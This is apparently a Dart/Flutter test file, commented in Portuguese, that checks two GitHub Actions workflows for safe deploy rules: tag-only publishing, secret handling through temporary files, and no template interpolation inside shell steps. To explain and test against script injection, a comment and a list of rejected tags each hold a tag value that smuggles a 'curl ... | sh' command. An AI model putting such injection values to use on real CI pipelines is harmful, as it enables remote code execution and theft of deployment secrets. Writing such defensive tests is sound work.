// A esteira também é código — e é o código que ninguém testa.
//
// Um erro de indentação no YAML só aparece no push, e um `if:` esquecido num
// passo que manda o site para o ar só aparece DEPOIS de o site ir para o ar,
// na loja errada. Estes testes leem o workflow de verdade e cobram as regras
// que precisam valer sempre.

import 'dart:io';

import 'package:flutter_test/flutter_test.dart';
import 'package:yaml/yaml.dart';

import '../../tool/web/lojas_web.dart';

/// O workflow fica na raiz do repositório; os testes rodam em
/// `app_loja_digital/`.
final _arquivo = File('../.github/workflows/web.yml');

void main() {
  late Map<dynamic, dynamic> workflow;
  late Map<dynamic, dynamic> jobs;

  setUpAll(() {
    expect(
      _arquivo.existsSync(),
      isTrue,
      reason: 'rode os testes a partir de app_loja_digital/',
    );
    workflow = loadYaml(_arquivo.readAsStringSync()) as Map;
    jobs = workflow['jobs'] as Map;
  });

  test('é YAML válido e tem gatilho e jobs', () {
    // `on` é palavra reservada no YAML 1.1: sem aspas viraria a chave `true`,
    // e o workflow nunca dispararia.
    expect(workflow.containsKey('on'), isTrue);
    expect(workflow['jobs'], isA<Map>());
  });

  test('os 3 jobs rodam no Linux (a loja não precisa de mac)', () {
    expect(jobs.keys, containsAll(['verificar', 'compilar', 'hosting']));
    for (final nome in ['verificar', 'compilar', 'hosting']) {
      expect(jobs[nome]['runs-on'], 'ubuntu-latest', reason: nome);
    }
  });

  test('o portão de qualidade roda analyze e testes antes de compilar', () {
    final comandos = _comandos(jobs['verificar']);
    expect(comandos.any((c) => c.contains('flutter analyze')), isTrue);
    expect(comandos.any((c) => c.contains('flutter test')), isTrue);
    expect(jobs['compilar']['needs'], 'verificar');
    expect(jobs['hosting']['needs'], 'compilar');
  });

  test('todo job trabalha dentro de app_loja_digital', () {
    // O repositório tem o app numa subpasta; sem isto o `flutter pub get`
    // roda na raiz e o job falha dizendo que não é um projeto Flutter.
    for (final nome in ['verificar', 'compilar']) {
      expect(
        jobs[nome]['defaults']['run']['working-directory'],
        'app_loja_digital',
        reason: nome,
      );
    }
    for (final passo in _passos(jobs['hosting'])) {
      if (passo['run'] == null) continue;
      final dentro = passo['working-directory'] == 'app_loja_digital';
      final soAviso = !'${passo['run']}'.contains('firebase-tools');
      expect(
        dentro || soAviso,
        isTrue,
        reason: 'passo "${passo['name']}" do hosting fora de app_loja_digital',
      );
    }
  });

  group('tag de release', () {
    test('o gatilho de tag casa com o formato que o Dart entende', () {
      final tags = ((workflow['on'] as Map)['push'] as Map)['tags'] as List;
      expect(tags, ['web-*-v*']);

      // O mesmo molde, preenchido: se o glob e o `lojaDaTag` discordarem, a
      // tag dispara a esteira e o build não sabe qual loja compilar.
      for (final id in lojasWeb.keys) {
        final tag = (tags.first as String)
            .replaceFirst('*', id)
            .replaceFirst('*', '1.0.0');
        expect(lojaDaTag(tag)?.storeId, id, reason: tag);
      }
    });

    test('o push filtra caminho só fora de tag', () {
      // `paths` junto com `tags` faz o GitHub comparar o diff do commit — e
      // numa tag ele pode vir vazio, engolindo o release em silêncio.
      final push = (workflow['on'] as Map)['push'] as Map;
      expect(push.containsKey('paths'), isFalse);
      expect(
        ((workflow['on'] as Map)['pull_request'] as Map)['paths'],
        contains('app_loja_digital/**'),
      );
    });

    test('quem resolve a tag é o Dart, não o shell', () {
      final comandos = _comandos(jobs['compilar']).join('\n');
      expect(comandos, contains('tool/build_web.dart --tag'));
    });
  });

  group('envio para o Hosting', () {
    test('só acontece em tag', () {
      expect(jobs['hosting']['if'], contains("github.ref_type == 'tag'"));
    });

    test('fica desligado enquanto não existir o secret', () {
      // Enquanto o dono não criar a chave, o job precisa terminar verde
      // avisando — e, principalmente, sem mandar nada para o ar.
      expect(
        '${jobs['hosting']['env']['TEM_CHAVE']}',
        contains('FIREBASE_SERVICE_ACCOUNT'),
      );
      for (final passo in _passos(jobs['hosting'])) {
        final comando = '${passo['run'] ?? ''}${passo['uses'] ?? ''}';
        final eAviso = comando.contains('::warning');
        expect(
          eAviso || '${passo['if']}' == "env.TEM_CHAVE == 'sim'",
          isTrue,
          reason: 'passo "${passo['name']}" roda sem conferir o secret',
        );
      }
    });

    test('manda só o alvo daquela loja, nunca todas', () {
      // `--only hosting` sem alvo publicaria TODAS as lojas do firebase.json,
      // inclusive as que não foram compiladas neste job (pasta vazia = loja
      // fora do ar).
      final envio = _comandos(
        jobs['hosting'],
      ).firstWhere((c) => c.contains('firebase-tools'));
      expect(envio, contains(r'--only "hosting:$LOJA"'));
      expect(envio, isNot(matches(RegExp(r'--only\s+hosting\s'))));
      expect(jobs['hosting']['env']['LOJA'], contains('needs.compilar'));
    });

    test('a chave entra por arquivo temporário, nunca no comando', () {
      final comandos = _comandos(jobs['hosting']).join('\n');
      expect(comandos, contains(r'$RUNNER_TEMP'));
      // O valor do secret só pode aparecer como variável de ambiente: na
      // linha de comando ele vaza para a lista de processos do runner.
      expect(comandos, isNot(contains(r'${{ secrets.')));
    });
  });

  test('nenhum script monta texto do GitHub dentro do comando', () {
    // `${{ github.ref_name }}` dentro de um `run:` é substituído como TEXTO
    // antes de o shell rodar. Nome de tag é livre: uma tag chamada
    // `web-loja_ju-v1"; curl algum.site | sh; echo "` viraria comando no
    // runner, que tem o secret do Hosting à mão. O jeito certo é passar por
    // `env:` e usar `$VARIAVEL` — o shell não reavalia o valor de uma
    // variável. Vale para todo job: quem vier copiar este arquivo copia certo.
    for (final nome in jobs.keys) {
      for (final comando in _comandos(jobs[nome])) {
        expect(
          comando,
          isNot(contains(r'${{')),
          reason: r'job: passe por env: e use $VARIAVEL no lugar — ' + nome,
        );
      }
    }
  });

  _servidor();
}

/// servidor.yml (L35): funções e regras por tag `servidor-v<x.y.z>`.
void _servidor() {
  group('servidor.yml', () {
    final arquivo = File('../.github/workflows/servidor.yml');
    late Map<dynamic, dynamic> wf;
    late Map<dynamic, dynamic> jobs;
    late Map<dynamic, dynamic> gatilho;

    setUpAll(() {
      expect(arquivo.existsSync(), isTrue);
      wf = loadYaml(arquivo.readAsStringSync()) as Map;
      jobs = wf['jobs'] as Map;
      gatilho = wf['on'] as Map;
    });

    test('3 jobs no Linux: testes das funções, das regras, e publicar', () {
      expect(jobs.keys, containsAll(['funcoes', 'regras', 'publicar']));
      for (final nome in jobs.keys) {
        expect(jobs[nome]['runs-on'], 'ubuntu-latest', reason: '$nome');
      }
    });

    group('1) a tag testa e, verde, publica', () {
      test('o gatilho é a tag servidor-v*, sem filtro de caminho', () {
        final push = gatilho['push'] as Map;
        expect(push['tags'], ['servidor-v*']);
        expect(push.containsKey('paths'), isFalse);
        expect(push.containsKey('branches'), isFalse);
      });

      test('roda os testes de functions/ e de test_rules/', () {
        expect(
          jobs['funcoes']['defaults']['run']['working-directory'],
          'app_loja_digital/functions',
        );
        expect(
          jobs['regras']['defaults']['run']['working-directory'],
          'app_loja_digital/test_rules',
        );
        for (final nome in ['funcoes', 'regras']) {
          final comandos = _comandos(jobs[nome]);
          expect(comandos, contains('npm ci'), reason: nome);
          expect(comandos, contains('npm test'), reason: nome);
        }
        // O emulador das regras precisa de Java.
        expect(
          _passos(
            jobs['regras'],
          ).any((p) => '${p['uses']}'.startsWith('actions/setup-java')),
          isTrue,
        );
      });

      test('teste vermelho não publica: publicar espera os dois', () {
        expect(jobs['publicar']['needs'], ['funcoes', 'regras']);
      });

      test('publica funções, regras do Firestore e do Storage no projeto', () {
        expect(wf['env']['PROJETO'], 'loja-digital-ju0714');
        final envio = _comandos(
          jobs['publicar'],
        ).firstWhere((c) => c.contains('firebase-tools'));
        expect(envio, contains('deploy'));
        expect(envio, contains(r'--only "functions,firestore:rules,storage"'));
        expect(envio, contains(r'--project "$PROJETO"'));
        expect(envio, contains('--non-interactive'));
        // --force apagaria função que está no ar e saiu do código.
        expect(envio, isNot(contains('--force')));
        final passo = _passos(
          jobs['publicar'],
        ).firstWhere((p) => '${p['run']}'.contains('firebase-tools'));
        expect(passo['working-directory'], 'app_loja_digital');
      });

      group('tag fora do formato fica vermelha antes de tudo', () {
        late RegExp formato;
        late Map passo;

        setUpAll(() {
          passo = _passos(jobs['publicar']).first;
          final m = RegExp(r'=~ (\S+) \]\]').firstMatch('${passo['run']}');
          expect(m, isNotNull, reason: 'o 1º passo confere a tag com =~');
          formato = RegExp(m!.group(1)!);
        });

        test('é o primeiro passo, roda sempre e para com erro', () {
          expect(passo['if'], isNull);
          expect('${passo['run']}', contains('exit 1'));
        });

        for (final tag in ['servidor-v1.0.0', 'servidor-v2.10.3']) {
          test('aceita $tag', () => expect(formato.hasMatch(tag), isTrue));
        }

        for (final tag in [
          'servidor-v1',
          'servidor-v1.0',
          'servidor-vabc',
          'servidor-v1.0.0-teste',
          'servidor-v1.0.0; curl x | sh',
          'xservidor-v1.0.0',
          'web-plataforma-v1.0.0',
        ]) {
          test('recusa "$tag"', () => expect(formato.hasMatch(tag), isFalse));
        }
      });
    });

    test('2) sem o secret: avisa, termina verde e não publica', () {
      expect(
        '${jobs['publicar']['env']['TEM_CHAVE']}',
        contains('secrets.FIREBASE_SERVICE_ACCOUNT'),
      );
      final passos = _passos(jobs['publicar']);
      final aviso = passos.where((p) => '${p['run']}'.contains('::warning'));
      expect(
        aviso.any((p) => p['if'] == "env.TEM_CHAVE != 'sim'"),
        isTrue,
        reason: 'falta o aviso de publicação desligada',
      );
      // Todo o resto, menos a conferência da tag (que só falha), depende
      // da chave.
      for (final p in passos.skip(1)) {
        final se = '${p['if']}';
        expect(
          se == "env.TEM_CHAVE != 'sim'" ||
              se.contains("env.TEM_CHAVE == 'sim'"),
          isTrue,
          reason:
              'passo "${p['name'] ?? p['uses']}" roda sem conferir o secret',
        );
      }
    });

    test('3) PR que toca funções ou regras só testa', () {
      final caminhos = (gatilho['pull_request'] as Map)['paths'] as List;
      expect(
        caminhos,
        containsAll([
          'app_loja_digital/functions/**',
          'app_loja_digital/test_rules/**',
          'app_loja_digital/firestore.rules',
          'app_loja_digital/storage.rules',
        ]),
      );
      expect(jobs['publicar']['if'], "github.ref_type == 'tag'");
    });

    test('4) só o job de publicar usa o environment', () {
      expect(jobs['publicar']['environment'], 'producao');
      for (final nome in ['funcoes', 'regras']) {
        expect(jobs[nome].containsKey('environment'), isFalse, reason: nome);
      }
    });

    group('5) a chave', () {
      test('entra por arquivo temporário, nunca no comando', () {
        final comandos = _comandos(jobs['publicar']).join('\n');
        expect(comandos, contains(r'$RUNNER_TEMP/conta.json'));
        expect(comandos, contains('umask 077'));
        expect(comandos, isNot(contains('echo "\$CHAVE')));
      });

      test('é apagada no fim, mesmo se o deploy falhar', () {
        final ultimo = _passos(jobs['publicar']).last;
        expect('${ultimo['if']}', contains('always()'));
        expect(
          '${ultimo['run']}',
          contains(r'rm -f "$RUNNER_TEMP/conta.json"'),
        );
      });
    });

    test('os parâmetros das funções vêm das vars, não ficam no padrão', () {
      final passo = _passos(
        jobs['publicar'],
      ).firstWhere((p) => '${p['run']}'.contains(r'.env.$PROJETO'));
      expect('${passo['env']['A2_OFFER_INGEST_URL']}', contains('vars.'));
      expect('${passo['run']}', contains('::warning'));
    });

    test('nenhum script monta texto do GitHub dentro do comando', () {
      for (final nome in jobs.keys) {
        for (final comando in _comandos(jobs[nome])) {
          expect(comando, isNot(contains(r'${{')), reason: '$nome: $comando');
        }
      }
    });
  });
}

List<Map> _passos(dynamic job) => (job['steps'] as List).cast<Map>();

List<String> _comandos(dynamic job) =>
    _passos(
      job,
    ).where((p) => p['run'] != null).map((p) => '${p['run']}').toList();
